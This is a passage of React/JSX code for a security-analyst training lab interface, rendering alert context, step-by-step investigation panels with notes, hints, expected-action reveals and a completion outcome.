          <div className="flex items-center gap-2 mb-1">
            <AlertTriangle className="w-3.5 h-3.5 text-yellow-400" />
            <span className="text-xs font-bold text-yellow-400">ALERT SUMMARY</span>
          </div>
          <p className="text-sm text-foreground/90">{enrichTextWithGlossary(scenario.alertSummary)}</p>
        </div>

        <div className="mt-3 p-3 rounded-lg bg-primary/5 border border-primary/10">
          <div className="flex items-center gap-2 mb-1">
            <FileText className="w-3.5 h-3.5 text-primary" />
            <span className="text-xs font-bold text-primary">CONTEXT</span>
          </div>
          <p className="text-xs text-muted-foreground">{enrichTextWithGlossary(scenario.context)}</p>
        </div>
      </div>

      {/* Investigation Steps */}
      <div className="space-y-3">
        {scenario.steps.map((step, i) => {
          const isActive = currentStep === i;
          const isCompleted = completedSteps.has(i);
          const isLocked = i > currentStep && !isCompleted;

          return (
            <div key={i} className={cn(
              'rounded-xl border transition-all',
              isActive ? 'border-primary/40 bg-card/80 shadow-lg shadow-primary/5' :
              isCompleted ? 'border-green-500/30 bg-green-500/5' :
              'border-border/30 bg-card/20 opacity-60'
            )}>
              <div 
                className="flex items-center gap-3 p-4 cursor-pointer"
                onClick={() => !isLocked && setLabState((current) => ({ ...current, currentStep: i }))}
              >
                <div className={cn(
                  'w-8 h-8 rounded-full flex items-center justify-center shrink-0 border',
                  isCompleted ? 'bg-green-500/20 border-green-500/40' :
                  isActive ? 'bg-primary/20 border-primary/40' :
                  'bg-secondary/30 border-border/50'
                )}>
                  {isCompleted ? (
                    <CheckCircle className="w-4 h-4 text-green-400" />
                  ) : (
                    <span className={cn('text-xs font-bold', isActive ? 'text-primary' : 'text-muted-foreground')}>{i + 1}</span>
                  )}
                </div>
                <div className="flex-1">
                  <h4 className={cn('text-sm font-semibold', isCompleted ? 'text-green-400' : '')}>{step.title}</h4>
                  <p className="text-xs text-muted-foreground">{step.instruction}</p>
                </div>
                {isActive && <Target className="w-4 h-4 text-primary animate-pulse" />}
              </div>

              {isActive && (
                <div className="px-4 pb-4 space-y-3">
                  {/* Analyst Notes */}
                  <div>
                    <label className="text-xs font-medium text-muted-foreground flex items-center gap-1.5 mb-1.5">
                      <MessageSquare className="w-3 h-3" /> Your Analysis
                    </label>
                    <Textarea
                      placeholder="Document your findings, observations, and reasoning..."
                      value={notes[i] || ''}
                      onChange={(e) => setLabState((current) => ({ ...current, notes: { ...current.notes, [i]: e.target.value } }))}
                      className="text-xs min-h-[80px] bg-background/50"
                    />
                  </div>

                  <div className="flex items-center gap-2">
                    {/* Hint Toggle */}
                    <Button
                      variant="outline" size="sm"
                      className="text-xs gap-1.5"
                      onClick={() => setLabState((current) => ({ ...current, showHint: { ...current.showHint, [i]: !current.showHint[i] } }))}
                    >
                      <Eye className="w-3 h-3" />
                      {showHint[i] ? 'Hide Hint' : 'Show Hint'}
                    </Button>

                    {/* Expected Action Toggle */}
                    <Button
                      variant="outline" size="sm"
                      className="text-xs gap-1.5"
                      onClick={() => setLabState((current) => ({ ...current, showExpected: { ...current.showExpected, [i]: !current.showExpected[i] } }))}
                    >
                      <Shield className="w-3 h-3" />
                      {showExpected[i] ? 'Hide Expected' : 'Senior Analyst View'}
                    </Button>

                    {/* Complete Step */}
                    <Button
                      size="sm"
                      className="text-xs gap-1.5 ml-auto"
                      onClick={() => handleComplete(i)}
                    >
                      <CheckCircle className="w-3 h-3" />
                      Complete Step
                    </Button>
                  </div>

                  {showHint[i] && (
                    <div className="p-3 rounded-lg bg-yellow-500/5 border border-yellow-500/20">
                      <span className="text-[10px] font-bold text-yellow-400 uppercase">Hint</span>
                      <p className="text-xs text-muted-foreground mt-1">{enrichTextWithGlossary(step.hint)}</p>
                    </div>
                  )}

                  {showExpected[i] && (
                    <div className="p-3 rounded-lg bg-green-500/5 border border-green-500/20">
                      <span className="text-[10px] font-bold text-green-400 uppercase">Expected Action</span>
                      <p className="text-xs text-foreground/90 mt-1">{enrichTextWithGlossary(step.expectedAction)}</p>
                    </div>
                  )}
                </div>
              )}
            </div>
          );
        })}
      </div>

      {/* Outcome */}
      {completedSteps.size === scenario.steps.length && (
        <div className="rounded-xl border border-green-500/30 bg-green-500/5 p-5">
          <div className="flex items-center gap-2 mb-2">
            <CheckCircle className="w-5 h-5 text-green-400" />
            <span className="font-bold text-green-400">Investigation Complete</span>
          </div>
          <p className="text-sm text-foreground/90">{enrichTextWithGlossary(scenario.expectedOutcome)}</p>
        </div>
      )}
    </div>
  );
};
